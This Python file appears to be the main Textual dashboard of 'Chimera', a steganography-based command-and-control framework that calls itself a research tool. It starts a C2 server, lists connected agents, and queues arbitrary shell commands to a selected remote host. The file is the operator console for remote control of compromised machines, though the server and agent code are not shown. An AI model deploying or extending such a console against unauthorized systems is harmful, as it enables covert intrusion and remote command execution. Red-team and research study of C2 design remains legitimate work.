"""Chimera — Main Textual Application.

Assembles the three-panel TUI dashboard:
  ┌─────────────┬──────────────────────────┐
  │  AGENTS     │  CONSOLE / LOGS          │
  │  (left)     │  (middle)                │
  │             │                          │
  ├─────────────┴──────────────────────────┤
  │  chimera>  command input  (bottom)     │
  └────────────────────────────────────────┘
"""

from __future__ import annotations

import asyncio
from pathlib import Path
from typing import Any

from textual.app import App, ComposeResult
from textual.containers import Horizontal
from textual.widgets import Footer, Header, Static
from textual.timer import Timer
from rich.text import Text

from chimera.banner import CHIMERA_BANNER, CHIMERA_BANNER_LINES, SUBTITLE_LINES
from chimera.database import Database
from chimera.http_server import C2Server, generate_carrier_image
from chimera.widgets.agent_list import AgentListWidget
from chimera.widgets.console_log import ConsoleLogWidget
from chimera.widgets.command_input import CommandInputWidget


CSS_PATH = Path(__file__).parent / "theme.tcss"


class ChimeraApp(App):
    """Steganography C2 Research Dashboard."""

    TITLE = "CHIMERA"
    SUB_TITLE = "Steganography C2 Dashboard"
    CSS_PATH = CSS_PATH

    BINDINGS = [
        ("ctrl+q", "quit", "Quit"),
        ("ctrl+l", "clear_log", "Clear Log"),
    ]

    def __init__(self, host: str = "0.0.0.0", port: int = 8443) -> None:
        super().__init__()
        self.db = Database()
        self._host = host
        self._port = port
        self._server: C2Server | None = None
        self._selected_agent: str | None = None
        self._refresh_timer: Timer | None = None

    # ── Layout ───────────────────────────────────────────────────────

    def compose(self) -> ComposeResult:
        yield Header(show_clock=True)
        yield Static(id="chimera-header")
        with Horizontal(id="main-container"):
            yield AgentListWidget()
            yield ConsoleLogWidget()
        yield CommandInputWidget()
        yield Footer()

    # ── Lifecycle ────────────────────────────────────────────────────

    async def on_mount(self) -> None:
        # Show startup animation
        await self._play_banner()

        # Ensure carrier image exists
        generate_carrier_image()

        # Connect database
        await self.db.connect()

        # Start C2 server
        self._server = C2Server(
            db=self.db,
            host=self._host,
            port=self._port,
            on_event=self._on_server_event,
        )
        await self._server.start()

        self._log("info", f"C2 server started on [bold]{self._host}:{self._port}[/bold]")
        self._log("info", "Waiting for agents…")
        self._log("info", "Type [bold cyan]help[/bold cyan] for available commands")

        # Auto-refresh agent list every 2 seconds
        self._refresh_timer = self.set_interval(2.0, self._refresh_agents)

    async def on_unmount(self) -> None:
        if self._refresh_timer:
            self._refresh_timer.stop()
        if self._server:
            await self._server.stop()
        await self.db.close()

    # ── Banner Animation ─────────────────────────────────────────────

    async def _play_banner(self) -> None:
        """Display the ASCII banner with a line-by-line reveal."""
        header: Static = self.query_one("#chimera-header", Static)
        lines: list[str] = []

        for line in CHIMERA_BANNER_LINES:
            lines.append(f"[bold cyan]{line}[/bold cyan]")
            header.update("\n".join(lines))
            await asyncio.sleep(0.08)

        for sub in SUBTITLE_LINES:
            lines.append(f"[dim magenta]  {sub}[/dim magenta]")
            header.update("\n".join(lines))
            await asyncio.sleep(0.15)

        await asyncio.sleep(0.5)

    # ── Server Event Handler ─────────────────────────────────────────

    async def _on_server_event(self, event: str, data: dict[str, Any]) -> None:
        """Called by the C2 server when something happens."""
        if event == "new_session":
            self._log(
                "session",
                f"🔥 New session: [bold]{data['hostname']}[/bold] "
                f"({data['ip']}) — {data['os']}",
            )
            self.notify(
                f"🐉 New Session!\n{data['hostname']} ({data['ip']})",
                title="CHIMERA",
                severity="information",
                timeout=5,
            )
            await self._refresh_agents()

        elif event == "heartbeat":
            pass  # silent, handled by periodic refresh

        elif event == "task_sent":
            self._log(
                "cmd",
                f"📤 Task sent to [bold]{data['agent_id'][:8]}…[/bold]: "
                f"[italic]{data['command']}[/italic]",
            )

        elif event == "result_received":
            self._log(
                "cmd",
                f"📥 Result from [bold]{data['agent_id'][:8]}…[/bold]:",
            )
            self._log("info", data.get("output", "(empty)"))

    # ── Command Handling ─────────────────────────────────────────────

    async def on_command_input_widget_command_submitted(
        self,
        event: CommandInputWidget.CommandSubmitted,
    ) -> None:
        parts = event.command.split(maxsplit=1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if cmd == "help":
            self._show_help()
        elif cmd == "list":
            await self._cmd_list()
        elif cmd == "interact":
            await self._cmd_interact(arg.strip())
        elif cmd == "shell":
            await self._cmd_shell(arg)
        elif cmd in ("exit", "quit"):
            self.exit()
        else:
            self._log("warn", f"Unknown command: [bold]{cmd}[/bold]. Type help.")

    def _show_help(self) -> None:
        self._log("info", "╔══════════════════════════════════════╗")
        self._log("info", "║  [bold cyan]CHIMERA COMMANDS[/bold cyan]                    ║")
        self._log("info", "╠══════════════════════════════════════╣")
        self._log("info", "║  [cyan]list[/cyan]            — List agents       ║")
        self._log("info", "║  [cyan]interact <id>[/cyan]   — Select agent      ║")
        self._log("info", "║  [cyan]shell <cmd>[/cyan]     — Run shell command ║")
        self._log("info", "║  [cyan]help[/cyan]            — This help         ║")
        self._log("info", "║  [cyan]exit[/cyan]            — Quit Chimera      ║")
        self._log("info", "╚══════════════════════════════════════╝")

    async def _cmd_list(self) -> None:
        agents = await self.db.get_all_agents()
        if not agents:
            self._log("warn", "No agents registered.")
            return
        self._log("info", f"[bold]{'ID':36s}  {'HOST':15s}  {'IP':15s}  STATUS[/bold]")
        for a in agents:
            status = "[green]ONLINE[/green]" if a.is_online else "[dim]OFFLINE[/dim]"
            self._log("info", f"{a.id:36s}  {a.hostname:15s}  {a.ip:15s}  {status}")

    async def _cmd_interact(self, agent_id: str) -> None:
        if not agent_id:
            self._log("warn", "Usage: interact <agent-id>")
            return
        # Allow partial ID match
        agents = await self.db.get_all_agents()
        matches = [a for a in agents if a.id.startswith(agent_id)]
        if len(matches) == 0:
            self._log("error", f"No agent matching [bold]{agent_id}[/bold]")
        elif len(matches) > 1:
            self._log("warn", "Multiple matches — be more specific.")
        else:
            self._selected_agent = matches[0].id
            self._log(
                "session",
                f"Interacting with [bold]{matches[0].hostname}[/bold] "
                f"({matches[0].id[:8]}…)",
            )

    async def _cmd_shell(self, command: str) -> None:
        if not command:
            self._log("warn", "Usage: shell <command>")
            return
        if self._selected_agent is None:
            self._log("warn", "No agent selected. Use: interact <id>")
            return
        cmd_id = await self.db.enqueue_command(self._selected_agent, command)
        self._log(
            "cmd",
            f"⏳ Queued command #{cmd_id} for "
            f"[bold]{self._selected_agent[:8]}…[/bold]: {command}",
        )

    # ── Helpers ──────────────────────────────────────────────────────

    async def _refresh_agents(self) -> None:
        agents = await self.db.get_all_agents()
        widget: AgentListWidget = self.query_one(AgentListWidget)
        widget.agents = agents

    def _log(self, severity: str, message: str) -> None:
        widget: ConsoleLogWidget = self.query_one(ConsoleLogWidget)
        widget.write_log(message, severity)

    def action_clear_log(self) -> None:
        log_widget = self.query_one(ConsoleLogWidget)
        rich_log = log_widget.query_one("#console-log")
        rich_log.clear()
